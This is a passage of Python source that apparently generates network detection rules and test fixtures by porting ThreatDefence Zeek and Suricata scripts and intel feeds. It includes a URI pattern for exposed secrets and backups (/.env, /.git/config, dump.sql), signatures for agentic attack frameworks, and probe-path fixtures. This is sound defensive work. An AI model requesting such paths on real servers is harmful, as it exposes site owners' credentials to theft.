    pick_k = lambda k: [s for s, kk in zip(parts, kinds) if kk == k]
    # Greedy: the longest start-anchored string, then each part a
    # condition still misses, in start, middle, end order.
    greedy = max(pick_k(0), key=len, default="")
    for k in (0, 1, 2):
        for c, part, kk in zip(conds, parts, kinds):
            if kk == k and not cond_holds(c, {c["field"]: [greedy]}):
                greedy += part
    for base in parts + [greedy, "".join(pick_k(0) + pick_k(1) + pick_k(2)), "".join(pick_k(1) + pick_k(0) + pick_k(2))]:
        yield from (base, base + "x", "x" + base, "/" + base, "/?" + base)


def fix_doc(proto, fv, tag):
    ev = "flow" if proto == "ip" else proto
    doc = {"timestamp": FIX_TIME, "event_type": ev, "proto": "UDP" if proto == "dns" else "TCP", "fixture": tag}
    for k in ("src_ip", "dest_ip"):
        doc[k] = fv[k]
    for k in ("src_port", "dest_port"):
        doc[k] = int(fv[k])
    if proto == "http":
        h = {"hostname": fv.get("http.hostname", "fixture.test"), "url": fv.get("http.url", fv.get("http.uri", "/fixture")),
             "http_method": fv.get("http.http_method", "GET")}
        for f in ("http.http_user_agent", "http.status"):
            if f in fv:
                h[f.split(".", 1)[1]] = int(fv[f]) if f == "http.status" and fv[f].isdigit() else fv[f]
        for key, block, names, extra in (("request_headers", "http.header", "http.header_names", REQ_HEADERS),
                                         ("response_headers", "http.response_header", "http.response_header_names", RESP_HEADERS)):
            lines = []
            for n, ln in enumerate(x for x in fv.get(block, "").split("\r\n") if x):
                k, sep, v = ln.partition(": ")
                lines.append((k, v) if sep and re.fullmatch(r"[!#$%&'*+.^_`|~0-9A-Za-z-]+", k) else (f"X-Fixture-{n}", ln))
            have = {k.lower() for k, _ in lines}
            lines += [(nm, "x") for nm in fv.get(names, "").split("\r\n") if nm and nm.lower() not in have]
            for f, name in extra.items():
                if f in fv:
                    lines.append((name, fv[f]))
            if lines:
                h[key] = [{"name": k, "value": v} for k, v in lines]
        doc["http"] = h
    elif proto == "dns":
        doc["dns"] = {"type": "query", "rrname": fv.get("dns.query", "fixture.test"), "rrtype": "A"}
    elif proto == "tls":
        doc["tls"] = {k.split(".", 1)[1]: fv[k] for k in ("tls.sni", "tls.subject", "tls.issuerdn") if k in fv} or {"sni": "fixture.test"}
    elif proto == "ssh":
        doc["ssh"] = {side: {"software_version": fv[f"ssh.{side}.software_version"]} for side in ("client", "server") if f"ssh.{side}.software_version" in fv}
    return doc


TOKEN = r"[!#$%&'*+.^_`|~0-9A-Za-z-]+"


def head_lines(fv, block, names, extra):
    """Header lines from a header block value, extra names and the single
    header fields (as fix_doc does for EVE)."""
    lines = []
    for n, ln in enumerate(x for x in fv.get(block, "").split("\r\n") if x):
        k, sep, v = ln.partition(": ")
        lines.append((k, v) if sep and re.fullmatch(TOKEN, k) else (f"X-Fixture-{n}", ln))
    have = {k.lower() for k, _ in lines}
    lines += [(nm, "x") for nm in fv.get(names, "").split("\r\n") if nm and nm.lower() not in have]
    lines += [(name, fv[f]) for f, name in extra.items() if f in fv]
    return lines


def http_msg(first, lines, body):
    if body:
        lines = lines + [("Content-Length", str(len(body.encode("utf-8"))))]
    if any(not re.fullmatch(TOKEN, k) or re.search(r"[\r\n]", v) for k, v in lines):
        return None
    return first + "\r\n" + "".join(f"{k}: {v}\r\n" for k, v in lines) + "\r\n" + body


def pcap_fixture(proto, fv, tag):
    """One TCP stream for TestNetworkPackPcapFixtures: the client's and the
    server's bytes, and optionally the length of each side's first segment."""
    fx = {"fixture": tag, "src": f"{fv['src_ip']}:{fv['src_port']}", "dst": f"{fv['dest_ip']}:{fv['dest_port']}"}
    if proto == "http":
        req = head_lines(fv, "http.header", "http.header_names", REQ_HEADERS)
        have = {k.lower() for k, _ in req}
        if "user-agent" not in have and "http.http_user_agent" in fv:
            req.insert(0, ("User-Agent", fv["http.http_user_agent"]))
        if "host" not in have:
            req.insert(0, ("Host", fv.get("http.hostname", "fixture.test")))
        target = fv.get("http.url", fv.get("http.uri", "/fixture"))
        method = fv.get("http.http_method", "GET")
        ok = re.fullmatch(r"/[!-~]*", target) and re.fullmatch(TOKEN, method)  # net/http reads an origin-form target
        client = ok and http_msg(f"{method} {target} HTTP/1.1", req, fv.get("http.http_request_body", "") + fv.get("tcp.payload", ""))
        status = fv.get("http.status", "200")
        server = re.fullmatch(r"[1-5][0-9]{2}", status) and http_msg(
            f"HTTP/1.1 {status} OK", head_lines(fv, "http.response_header", "http.response_header_names", RESP_HEADERS),
            fv.get("http.http_response_body", "") + fv.get("tcp.toclient.payload", ""))
        if not client or not server:
            return None
        fx.update(client=client, server=server)
    else:
        fx.update(client=fv.get("tcp.payload", "fixture\r\n"), server=fv.get("tcp.toclient.payload", ""))
    for side, f in (("client", "tcp.first_segment_len"), ("server", "tcp.toclient.first_segment_len")):
        if f in fv:
            if not fv[f].isdigit() or not 0 < int(fv[f]) <= len(fx[side]):
                return None
            fx[side + "_first"] = int(fv[f])
    return fx


def printable(s):
    """Python mirror of endpoint printable (each UTF-8 byte of a dropped
    character becomes a dot)."""
    return "".join(ch if ch in "\t\n\r" or " " <= ch <= "~" or (ord(ch) >= 0x80 and graphic(ch)) else "." * len(ch.encode("utf-8")) for ch in s)


def http_parse(data, request):
    """(first line parts, header lines, body) of one complete HTTP message, or None."""
    head, sep, rest = data.partition("\r\n\r\n")
    m = re.fullmatch(r"([A-Z]+) (/\S*) (HTTP/1\.[01])" if request else r"(HTTP/1\.[01]) ([0-9]{3}) .*", head.split("\r\n")[0])
    if not sep or not m:
        return None
    lines = [tuple(ln.split(":", 1)) for ln in head.split("\r\n")[1:] if ":" in ln]
    return m.groups(), lines, rest.encode("utf-8")[:int(header_get(lines, "Content-Length") or 0)].decode("utf-8", "replace")


def pcap_raw(fx):
    """Python mirror of the Raw fields endpoint/pcaphttp.go gives one
    stream (one transaction) and the derived fields rules read."""
    if fx is None:
        return {}
    raw = {}

    def put(k, v):
        if v not in (None, ""):
            raw.setdefault(k, []).append(str(v))
    for k, v in zip(("src_ip", "src_port"), fx["src"].rsplit(":", 1)):
        put(k, v)
    for k, v in zip(("dest_ip", "dest_port"), fx["dst"].rsplit(":", 1)):
        put(k, v)
    for side, pre in (("client", "tcp."), ("server", "tcp.toclient.")):
        if fx[side]:
            put(pre + "payload", fx[side][:4096])
            put(pre + "first_segment_len", fx.get(side + "_first", len(fx[side])))
    req, resp = http_parse(fx["client"], True), http_parse(fx["server"], False)
    if req is None:
        return raw
    (method, target, _), lines, body = req
    put("http.url", target)
    put("http.uri", suricata_uri(target))
    put("http.http_method", method)
    put("http.hostname", re.sub(r":\d+$", "", header_get(lines, "Host")))
    put("http.http_user_agent", header_get(lines, "User-Agent"))
    if lines:
        put("http.header", header_block(lines, "Cookie"))
        put("http.header_names", "\r\n" + "\r\n".join(list({k.lower(): k for k, _ in reversed(lines)}.values())[::-1]) + "\r\n\r\n")
    for f, name in REQ_HEADERS.items():
        put(f, header_get(lines, name))
    put("http.http_request_body", printable(body))
    if resp:
        (_, status), lines, body = resp
        put("http.status", status)
        if lines:
            put("http.response_header", header_block(lines, "Set-Cookie"))
            put("http.response_header_names", "\r\n" + "\r\n".join(list({k.lower(): k for k, _ in reversed(lines)}.values())[::-1]) + "\r\n\r\n")
        for f, name in RESP_HEADERS.items():
            put(f, header_get(lines, name))
        put("http.http_response_body", printable(body))
    return raw


def pick_addr(field, conds, negs, cands):
    for a in cands:
        raw = {field: [a]}
        if all(cond_holds(c, raw) for c in conds) and not any(cond_holds(c, raw) for c in negs):
            return a
    raise Unsupported(f"fixture: no {field}")


def native_fixtures(r, proto):
    """(positive, negative) EVE events, or pcap streams for a rule on pcap
    records, for one native rule."""
    if r["match"]["logsource"]["product"] == "pcap":
        make, raw_of = (lambda fv, tag: pcap_fixture(proto, fv, tag)), pcap_raw
    else:
        make, raw_of = (lambda fv, tag: fix_doc(proto, fv, tag)), eve_raw
    s = r["match"]["selections"]
    conds, negs = s["match"][0], [s[k][0][0] for k in s if k != "match"]
    by_field = {}
    for c in conds:
        by_field.setdefault(c["field"], []).append(c)
    fv = {}
    for f in ("src_ip", "dest_ip", "src_port", "dest_port"):
        fc, fn = by_field.pop(f, []), [c for c in negs if c["field"] == f]
        nets = [str(next(iter(ipaddress.ip_network(v, strict=False).hosts()), ipaddress.ip_network(v, strict=False).network_address))
                for c in fc if "cidr" in c["mods"] for v in c["values"] if v != "%home_net%"]
        ports = [v for c in fc if "num" in c["mods"] for v in c["values"]]
        cands = (ports + ["80", "50000"]) if f.endswith("port") else (nets + FIX_ADDRS)
        if raw_of is pcap_raw:  # a TCP stream needs two different ends
            cands = (ports + ["50000", "80"]) if f == "src_port" else [a for a in cands if a != fv.get("src_ip")]
        fv[f] = pick_addr(f, fc, fn, cands)
    cands = {}
    for f, fc in by_field.items():
        fn, seen = [c for c in negs if c["field"] == f], []
        for pick in range(4):
            for v in gen_value(fc, pick):
                v = v or "fixture"
                if v not in seen and all(cond_holds(c, {f: [v]}) for c in fc) and not any(cond_holds(c, {f: [v]}) for c in fn):
                    seen.append(v)
        cands[f] = seen[:8]
    for combo in itertools.islice(itertools.product(*cands.values()), 4096):
        fv.update(zip(cands, combo))
        if rule_holds(r, raw_of(make(fv, "x"))):
            break
    else:
        raise Unsupported("fixture: no positive event")
    pos = make(fv, r["id"] + ":match")
    # Negative: one character of one matched value changed.
    for f in [c["field"] for c in conds if c["values"] != [""]] + ["src_ip", "dest_ip"]:
        v = fv[f]
        if f.endswith("_ip"):
            tries = [a for a in FIX_ADDRS if a != v and (raw_of is eve_raw or a not in (fv["src_ip"], fv["dest_ip"]))]
        elif f.endswith("_port"):
            tries = [p for p in ("80", "50000", "1") if p != v]
        else:
            tries = [v[:i] + rep + v[i + 1:] for i in range(len(v)) for rep in "#Q0" if v[i] != rep and " " <= v[i] <= "~"]
        for nv in tries:
            alt = dict(fv, **{f: nv})
            alt_fx = make(alt, r["id"] + ":nomatch")
            if alt_fx is not None and not rule_holds(r, raw_of(alt_fx)):
                return pos, alt_fx
    raise Unsupported("fixture: no negative event")


# ---------------------------------------------------------------- Zeek behaviours, intel, datasets, JA4 (PR 4d-2b)
# Hand ports of upstream Zeek scripts and data files to fields rules in the
# network pack. Each port names the .zeek lines it follows and an anchor:
# text that must still be in that file, so an upstream edit stops the
# generator instead of shipping a stale port. Fixtures (one positive and
# one negative set of log lines per rule) go to EXTRA_FIXTURES and are
# proved in Go by correlate.TestNetworkExtraFixtures through the real Zeek
# and EVE adapters and the hunt engine.
EXTRA_FIXTURES = "testdata/upstream/threatdefence/network/extra.jsonl"
JA4_LABELS = "rules/upstream/ja4-labels.json"
ZB = "behaviors/zeek/agentic-behaviors/"
HOME = ["%home_net%"]
ESTABLISHED = ["S1", "S2", "S3", "SF", "RSTO", "RSTR"]  # Zeek conn_state after connection_established
BACKUP_URI = (r"/\.git/(HEAD|config)|/\.env(\.bak|\.old|\.backup|\.local)?($|\?)|/\.hg/|/\.svn/|(?i:backup\.(zip|tar|tar\.gz|sql))"
              r"|(?i:db_back)|(?i:database\.sql)|(?i:dump\.sql)|(?i:wp-config\.php\.(bak|old|save))|(?i:web\.config\.(bak|old))")
MODEL_HOSTS = ("api.deepseek.com dashscope.aliyuncs.com dashscope-intl.aliyuncs.com dashscope-us.aliyuncs.com open.bigmodel.cn api.z.ai "
               "api.moonshot.cn api.moonshot.ai api.kimi.com code.kimi.com api.kimi.ai api.minimax.io api.minimax.cn api.minimaxi.com "
               "ark.cn-beijing.volces.com api.siliconflow.cn api.siliconflow.com api.stepfun.com api.stepfun.ai tokenhub.tencentmaas.com "
               "api.lkeap.cloud.tencent.com api.hunyuan.cloud.tencent.com qianfan.baidubce.com api.xiaomimimo.com api-inference.modelscope.cn "
               "openrouter.ai api.novita.ai zenmux.ai api.ofox.ai api.together.xyz api.groq.com api.tensorx.ai "
               "api.openai.com api.anthropic.com generativelanguage.googleapis.com api.mistral.ai api.x.ai").split()
REALMS = "cairn|pentagi|cyberstrikeai|cyberstrike|hexstrike|redamon|decepticon|open-kritt|kritt|t3mp3st|pojun|antifox"


def c(field, mods, *values):
    return {"field": field, "mods": list(mods), "values": list(values)}


def zdoc(log, tag, **f):
    """A Zeek JSON log line (dotted keys as Zeek writes them)."""
    base = {"ts": "2026-12-13T10:00:00.000000Z", "uid": tag, "id.orig_h": "203.0.113.10", "id.orig_p": 50000,
            "id.resp_h": "10.0.0.5", "id.resp_p": 80}
    base.update({k.replace("__", "."): v for k, v in f.items()})
    return {"log": log, "doc": base}


def edoc(tag, http=None, **f):
    base = {"timestamp": "2026-12-13T10:00:00.000000+0000", "event_type": "http", "src_ip": "203.0.113.10", "src_port": 50000,
            "dest_ip": "10.0.0.5", "dest_port": 80, "proto": "TCP", "fixture": tag}
    base.update(f)
    if http is not None:
        base["http"] = http
    return {"log": "eve", "doc": base}


def resp_headers(*pairs):
    return {"hostname": "h.test", "url": "/", "http_method": "GET", "status": 401,
            "response_headers": [{"name": n, "value": v} for n, v in pairs]}


def zeek_ports():
    """The hand-ported Zeek behaviour units (ledger ZEEK-*)."""
    web = {"category": "webserver"}
    zeek = {"product": "zeek", "category": "network"}
    suri = {"product": "suricata", "category": "network"}
    tool_uri = r"^/api/command(\?|$)|^/api/tools/[^/?]+"
    out = [
        dict(id="TD_ZEEK_ARTEX_PROBEPATH", title="ARTEX placeholder probe path in a request URI",
             ref="frameworks/artex/zeek/artex/main.zeek:49-51,101-102", anchor="/Notexist-xyz/", sev="MEDIUM", attack="T1595.002",
             ls=web, sels={"probe": [[c("cs-uri", ["re"], r"(?i:zzz-nonexistent)|(?i:zzz_nonexistent)|Notexist-xyz|code=AAAA&state=notvalidb64!!")]]},
             cond="probe",
             pos=[zdoc("http", "p", method="GET", host="h.test", uri="/zzz-nonexistent-xyz123", status_code=404)],
             neg=[zdoc("http", "n", method="GET", host="h.test", uri="/zzz-existent-xyz123", status_code=404)]),
        dict(id="TD_ZEEK_HEX_TOOLAPI", title="HexStrike tool API request (POST /api/command or /api/tools/<tool> to port 8888)",
             ref="frameworks/hexstrike/zeek/hexstrike/main.zeek:41-44,66-68", anchor="api_ports: set[port] = { 8888/tcp }",
             sev="HIGH", attack="T1059",
             ls=web, sels={"request": [[c("cs-method", ["cased"], "POST"), c("cs-uri", ["re"], tool_uri)]],
                           "port": [[c("id.resp_p", ["num"], "8888")], [c("dest_port", ["num"], "8888")]]},
             cond="request and port",
             pos=[zdoc("http", "p", **{"id.resp_p": 8888}, method="POST", host="h.test", uri="/api/tools/nmap", status_code=200)],
             neg=[zdoc("http", "n", **{"id.resp_p": 8080}, method="POST", host="h.test", uri="/api/tools/nmap", status_code=200)]),
        dict(id="TD_ZEEK_LUAN_UA", title="LuaN1aoAgent research or fetch tool user agent",
             ref="frameworks/luan1aoagent/zeek/luan1aoagent/main.zeek:29-32,57-62", anchor="/^LuaN1aoAgent\\//", sev="MEDIUM",
             attack="T1595.002", ls=web,
             sels={"tool": [[c("cs-user-agent", ["re"], r"^LuaN1aoAgent/")]],
                   "browser": [[c("cs-user-agent", ["cased"], "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/124.0 Safari/537.36")]]},
             cond="tool or browser",
             pos=[zdoc("http", "p", method="GET", host="h.test", uri="/", user_agent="LuaN1aoAgent/1.2")],
             neg=[zdoc("http", "n", method="GET", host="h.test", uri="/", user_agent="xLuaN1aoAgent/1.2")]),
        dict(id="TD_ZEEK_LUAN_COOKIE", title="LuaN1aoAgent workbench CSRF cookie set by a server",
             ref="frameworks/luan1aoagent/zeek/luan1aoagent/main.zeek:38,65-67", anchor="/^luanniao_csrf=/", sev="HIGH",
             attack="T1071.001", ls=suri, sels={"cookie": [[c("http.response_cookie", ["re"], r"(?:\A|, )luanniao_csrf=")]]},
             cond="cookie",
             pos=[edoc("p", resp_headers(("Set-Cookie", "luanniao_csrf=abc; Path=/")))],
             neg=[edoc("n", resp_headers(("Set-Cookie", "session=1; luanniao_csrf=abc")))]),
        dict(id="TD_ZEEK_B_REALM", title="Basic auth realm naming an agentic attack framework",
             ref=ZB + "console-auth-realm.zeek:23-38", anchor="open-kritt|kritt|t3mp3st|pojun|antifox", sev="MEDIUM",
             attack="T1071.001", ls=suri,
             sels={"realm": [[c("http.response_header", ["re"], r"(?im)^www-authenticate: [^\r\n]*realm=\x22(?:" + REALMS + r")[\x22 ]")]]},
             cond="realm",
             pos=[edoc("p", resp_headers(("WWW-Authenticate", 'Basic realm="Cairn Console"')))],
             neg=[edoc("n", resp_headers(("WWW-Authenticate", 'Basic realm="Cairns"')))]),
        dict(id="TD_ZEEK_ARTEX_AUTH", title="ARTEX console Basic auth realm or X-Artex-Auth header served",
             ref="frameworks/artex/zeek/artex/main.zeek:85,111-125", anchor='r$name == "X-ARTEX-AUTH"', sev="MEDIUM",
             attack="T1071.001", ls=suri,
             sels={"auth": [[c("http.response_header", ["re"], r"(?im)^(?:www-authenticate: [^\r\n]*realm=\x22artex[\x22 ]|x-artex-auth:)")]]},
             cond="auth",
             pos=[edoc("p", resp_headers(("WWW-Authenticate", 'Basic realm="ARTEX Gateway"')))],
             neg=[edoc("n", resp_headers(("WWW-Authenticate", 'Basic realm="Artexa"')))]),
        dict(id="TD_ZEEK_B_BACKUP_SERVED", title="Configuration or backup file served to an outside address",
             ref=ZB + "config-backup-and-wsus.zeek:29-32,44-56,87-100", anchor="const backup_min_bytes: count = 16", sev="HIGH",
             attack="T1552.001", ls=web,
             sels={"request": [[c("cs-uri", ["re"], BACKUP_URI), c("sc-status", ["re"], r"^(200|206)$")]],
                   "inside": [[c("id.orig_h", ["cidr", "expand"], *HOME)], [c("src_ip", ["cidr", "expand"], *HOME)]],
                   "size": [[c("response_body_len", ["re"], r"^(1[6-9]|[2-9][0-9]|[1-9][0-9]{2,})$")],
                            [c("http.length", ["re"], r"^(1[6-9]|[2-9][0-9]|[1-9][0-9]{2,})$")]],
                   "page": [[c("resp_mime_types[0]", ["re"], r"^(text/html|application/xhtml\+xml|text/json|application/json)")],
                            [c("http.http_content_type", ["re"], r"^(text/html|application/xhtml\+xml|text/json|application/json)")]],
                   "archive_text": [[c("cs-uri", ["re"], r"(?i:\.(zip|tar|gz|tgz|bz2|7z|rar)($|\?))"), c("resp_mime_types[0]", ["re"], r"^text/")],
                                    [c("cs-uri", ["re"], r"(?i:\.(zip|tar|gz|tgz|bz2|7z|rar)($|\?))"), c("http.http_content_type", ["re"], r"^text/")]]},
             cond="request and size and not inside and not page and not archive_text",
             pos=[zdoc("http", "p", method="GET", host="h.test", uri="/.git/HEAD", status_code=200, response_body_len=23,
                       resp_mime_types=["text/plain", "text/html"])],  # only the first type counts
             neg=[zdoc("http", "n", method="GET", host="h.test", uri="/.git/HEAD", status_code=200, response_body_len=23,
                       resp_mime_types=["text/html"])]),
        dict(id="TD_ZEEK_B_BACKUP_SWEEP", title="One outside address asked for five or more configuration or backup paths in an hour",
             ref=ZB + "config-backup-and-wsus.zeek:29-32,40-41,59-85", anchor="const backup_sweep_paths: count = 5", sev="MEDIUM",
             attack="T1595.003", ls=zeek,
             sels={"request": [[c("uri", ["re"], BACKUP_URI)]], "inside": [[c("id.orig_h", ["cidr", "expand"], *HOME)]]},
             cond="request and not inside",
             corr={"type": "value_count", "group_by": ["id.orig_h"], "field": "uri", "timespan": "1h", "gte": 5},
             pos=[zdoc("http", f"p{i}", ts=f"2026-12-13T10:0{i}:00.000000Z", method="GET", host="h.test", uri=u)
                  for i, u in enumerate(["/.git/HEAD", "/.env", "/backup.zip", "/dump.sql", "/.svn/entries"])],
             neg=[zdoc("http", f"n{i}", ts=f"2026-12-13T10:0{i}:00.000000Z", method="GET", host="h.test", uri=u)
                  for i, u in enumerate(["/.git/HEAD", "/.env", "/backup.zip", "/dump.sql", "/.git/HEAD"])]),
        dict(id="TD_ZEEK_B_WSUS_PORT", title="Outside address connected to a WSUS port (8530 or 8531)",
             ref=ZB + "config-backup-and-wsus.zeek:37,102-107", anchor="const wsus_ports: set[port] = { 8530/tcp, 8531/tcp }",
             sev="MEDIUM", attack="T1595.002", ls=zeek,
             sels={"conn": [[c("proto", ["cased"], "tcp"), c("id.resp_p", ["num"], "8530", "8531"), c("conn_state", ["cased"], *ESTABLISHED),
                             c("id.resp_h", ["cidr", "expand"], *HOME)]],
                   "inside": [[c("id.orig_h", ["cidr", "expand"], *HOME)]]},
             cond="conn and not inside",
             pos=[zdoc("conn", "p", **{"id.resp_p": 8530}, proto="tcp", conn_state="SF", history="ShADadFf")],
             neg=[zdoc("conn", "n", **{"id.resp_p": 8530}, proto="tcp", conn_state="S0", history="S")]),
        dict(id="TD_ZEEK_B_MODEL_API", title="Inside host opened TLS to a model API or model gateway",
             ref=ZB + "model-api-from-servers.zeek:25-42,60-73", anchor='"api.openai.com", "api.anthropic.com"', sev="LOW",
             attack="T1588.007", ls=zeek,
             sels={"sni": [[c("server_name", ["re"], r"(?i)(?:^|\.)(?:" + "|".join(re.escape(h) for h in MODEL_HOSTS) + r")\z"),
                            c("id.orig_h", ["cidr", "expand"], *HOME)]]},
             cond="sni",
             pos=[zdoc("ssl", "p", **{"id.orig_h": "10.0.0.7", "id.resp_h": "203.0.113.20", "id.resp_p": 443}, server_name="eu.api.openai.com")],
             neg=[zdoc("ssl", "n", **{"id.orig_h": "10.0.0.7", "id.resp_h": "203.0.113.20", "id.resp_p": 443}, server_name="api.openai.com.evil.test")]),
        dict(id="TD_ZEEK_CSAI_CERT", title="CyberStrikeAI console certificate (subject and issuer CN=CyberStrikeAI)",
             ref="frameworks/cyberstrikeai/zeek/cyberstrikeai/main.zeek:57,133-140", anchor="/(^|,)CN=CyberStrikeAI(,|$)/",
             sev="HIGH", attack="T1071.001", ls=zeek,
             sels={"cert": [[c("certificate.subject", ["re"], r"(^|,)CN=CyberStrikeAI(,|$)"), c("certificate.issuer", ["re"], r"(^|,)CN=CyberStrikeAI(,|$)")]]},
             cond="cert",
             pos=[zdoc("x509", "p", **{"certificate.subject": "CN=CyberStrikeAI,O=Lab", "certificate.issuer": "CN=CyberStrikeAI,O=Lab", "certificate.serial": "01"})],
             neg=[zdoc("x509", "n", **{"certificate.subject": "CN=CyberStrikeAI,O=Lab", "certificate.issuer": "CN=Lab CA", "certificate.serial": "01"})]),
    ]
    return out


def zeek_notices(td, tracked):
    """Every Notice::Type the upstream Zeek packages raise, as module::name."""
    names, files = set(), []
    for rel in sorted(p for p in tracked if p.endswith(".zeek") and (p.startswith("frameworks/") or p.startswith("behaviors/"))):
        s = (td / rel).read_text(encoding="utf-8")
        mods = re.findall(r"^module\s+([A-Za-z0-9_]+);", s, re.M)
        for m in re.finditer(r"redef enum Notice::Type \+= \{(.*?)\};", s, re.S):
            if len(mods) != 1:
                sys.exit(f"{rel}: notice types without one module")
            for n in re.sub(r"##[^\n]*", "", m.group(1)).split(","):
                if n.strip():
                    if not re.fullmatch(r"[A-Za-z][A-Za-z0-9_]{0,63}", n.strip()):
                        sys.exit(f"{rel}: notice name {n.strip()!r}")
                    names.add(f"{mods[0]}::{n.strip()}")
            files.append(rel)
    return sorted(names), sorted(set(files))


def intel_rows(td, tracked, scope):
    rows = []
    for rel in sorted(p for p in tracked if p.startswith(scope + "/") and p.endswith(".intel")):
        for n, line in enumerate((td / rel).read_text(encoding="utf-8").splitlines(), 1):
            if not line.strip() or line.startswith("#"):
                continue
            f = line.split("\t")
            if len(f) < 3:
                sys.exit(f"{rel}:{n}: intel line with {len(f)} fields")
            lvl = re.search(r"\b(high|medium|low)\b:", f[3] if len(f) > 3 else "")
            if not lvl:
                sys.exit(f"{rel}:{n}: intel row without a high/medium/low level in meta.desc")
            rows.append((rel, f[0], f[1], lvl.group(1), f[3]))
    return rows


def ip_list(values, where):
    out = []
    for v in values:
        try:
            net = ipaddress.ip_network(v, strict=True)
        except ValueError:
            sys.exit(f"{where}: {v!r} is not an address")
        if not net.is_global:
            sys.exit(f"{where}: {v} is not a global address: a rule on it would match ordinary internal traffic")
        out.append(v)
    return out


def text_values(values, where):
    for v in values:
        if not v or len(v) > 512 or any(ord(ch) < 0x20 or ord(ch) > 0x7e for ch in v):
            sys.exit(f"{where}: value {v[:40]!r} is empty, long or not printable ASCII")
    return values


def convert_extra(td, tracked, blobs, td_commit, valid_attack):
    """Zeek behaviour ports, Zeek intel, the Suricata IPv4 dataset, the ARTEX
    JA4 values and the X-Artex-Proxy header: rules, fixtures, JA4 labels,
    consumed files."""
    rules, fixtures, consumed, uses, context = [], [], set(), {}, {}

    def add(p, refs, desc, fp, conf="medium"):
        for r in refs:
            uses.setdefault(r.split(":")[0], []).append(p["id"])
        m = {"type": "fields", "logsource": p["ls"], "selections": p["sels"], "condition": p["cond"]}
        if p.get("corr"):
            m["correlation"] = p["corr"]
        rules.append({"id": p["id"], "title": p["title"], "description": desc, "severity": p["sev"], "confidence": conf,
                      "false_positive_notes": fp, "mitre_attack": p["attack"] if p["attack"] in valid_attack else "",
                      "references": [f"{REPO_URL}/blob/{td_commit}/{r.split(':')[0]}" for r in refs]
                      + [f"git-blob:{blobs[r.split(':')[0]]}" for r in refs] + [f"upstream:{r}" for r in refs],
                      "match": m})
        for kind, docs in (("match", p["pos"]), ("nomatch", p["neg"])):
            fixtures.append({"rule": p["id"], "expect": kind, "lines": docs})

    for p in zeek_ports():
        path = p["ref"].split(":")[0]
        if path not in blobs or p["anchor"] not in (td / path).read_text(encoding="utf-8"):
            sys.exit(f"{p['id']}: {p['ref']} no longer holds {p['anchor']!r}; re-port it")
        consumed.add(path)
        add(p, [p["ref"]], f"Port of the ThreatDefence Zeek script {p['ref']} as a fields rule (hand-ported data, not run).",
            "The upstream script's own conditions; Zeek's local networks are --home-net (default RFC 1918). EVE header fields need dump-all-headers.")

    notes, nfiles = zeek_notices(td, tracked)
    add(dict(id="TD_ZEEK_META_NOTICE", title="Zeek notice raised by a ThreatDefence Zeek package", sev="MEDIUM", attack="",
             ls={"product": "zeek-notice", "category": "external_alert"},
             sels={"note": [[c("note", ["cased"], *notes)]]}, cond="note",
             pos=[zdoc("notice", "p", note="AgenticBehaviors::Backup_File_Served", msg="m")],
             neg=[zdoc("notice", "n", note="Scan::Port_Scan", msg="m")]),
        [ZB + "main.zeek:62-65"], f"A Zeek notice.log line whose note is one of the {len(notes)} notice types the ThreatDefence Zeek packages define. The notice is Zeek's verdict; the finding stays an external-alert lead.",
        "Zeek's own verdict, from the upstream scripts and their redef settings. Check the traffic.")

    zeek = {"product": "zeek", "category": "network"}
    established = [c("conn_state", ["cased"], *ESTABLISHED)]
    level_rank = {"low": 0, "medium": 1, "high": 2}
    for scope, kind in (("frameworks", "ADDR"), ("frameworks", "SUBNET"), ("frameworks", "SOFTWARE"),
                        ("retired", "SOFTWARE"), ("retired", "DOMAIN"), ("retired", "URL")):
        rows = [r for r in intel_rows(td, tracked, scope) if r[2] == "Intel::" + kind]
        if not rows:
            sys.exit(f"{scope} Intel::{kind}: no rows")
        consumed |= {r[0] for r in rows}
        best = {}  # value -> (level, file, desc): a value listed twice keeps its highest level
        for rel, v, _, lvl, desc in rows:
            if v not in best or level_rank[lvl] > level_rank[best[v][0]]:
                best[v] = (lvl, rel, desc)
        # Upstream's level (meta.desc "<framework> high|medium|low:"): low rows, and the
        # "context only" ones among them, are context for an analyst, not detections.
        for v, (lvl, rel, desc) in best.items():
            if lvl == "low":
                context.setdefault(rel, {})[v] = "upstream level low" + (", context only" if "context only" in desc.lower() else "") + f" (Intel::{kind})"
        where = f"{scope} Intel::{kind}"
        for lvl in ("high", "medium"):
            vals = sorted(v for v, (l, _, _) in best.items() if l == lvl)
            if not vals:
                continue
            files = sorted({best[v][1] for v in vals})
            rid = f"TD_ZINTEL_{scope.upper()}_{kind}_{lvl.upper()}"
            if kind in ("ADDR", "SUBNET"):
                vals = ip_list(vals, where)
                first = str(next(iter(ipaddress.ip_network(vals[0]).hosts()), ipaddress.ip_network(vals[0]).network_address))
                # Zeek: connection_established (both sides), and an IP in the Host header (http-headers.zeek).
                sels = {"intel": [established + [c("id.orig_h", ["cidr"], *vals)], established + [c("id.resp_h", ["cidr"], *vals)],
                                  [c("host", ["cidr"], *vals)]]}
                pos = [zdoc("conn", "p", **{"id.resp_h": first}, proto="tcp", conn_state="SF", history="ShADadFf")]
                neg = [zdoc("conn", "n", **{"id.resp_h": first}, proto="tcp", conn_state="S0", history="S")]
                how = "a completed TCP connection from or to the address (conn.log, established states), or the address as the HTTP Host header"
            elif kind == "SOFTWARE":
                vals = text_values(vals, where)
                # Intel lowercases indicator and value: a caseless whole-value match on the User-Agent header.
                sels = {"intel": [[c("user_agent", [], *(sigma_lit(v) for v in vals))]]}
                pos = [zdoc("http", "p", method="GET", host="h.test", uri="/", user_agent=vals[0].upper())]
                neg = [zdoc("http", "n", method="GET", host="h.test", uri="/", user_agent=vals[0] + " x")]
                how = "the whole HTTP User-Agent value, case ignored (Intel::SOFTWARE, http-headers.zeek)"
            else:
                sys.exit(f"{where}: {len(vals)} {lvl} row(s) now; port Intel::{kind} before shipping them")
            add(dict(id=rid, title=f"Zeek intel {kind.lower()} rated {lvl} in the ThreatDefence {scope} feeds ({len(vals)} value(s))",
                     sev=lvl.upper(), attack="T1071.001", ls=zeek, sels=sels, cond="intel", pos=pos, neg=neg), files,
                f"The Intel::{kind} rows the ThreatDefence {scope}/*/zeek/intel files rate {lvl} (meta.desc), matched as the Zeek Intel framework sees them: {how}. Rows rated low are context, listed in the inventory, not matched.",
                "Reported indicators can be reassigned or shared (hosting, CDNs, common libraries). Check the traffic and the report it came from (meta.url in the intel file).",
                conf=lvl)

    # feeds/suricata/agentic-datasets.rules sids 3801070/71 over td-ipv4.lst.
    lst = "feeds/suricata/td-ipv4.lst"
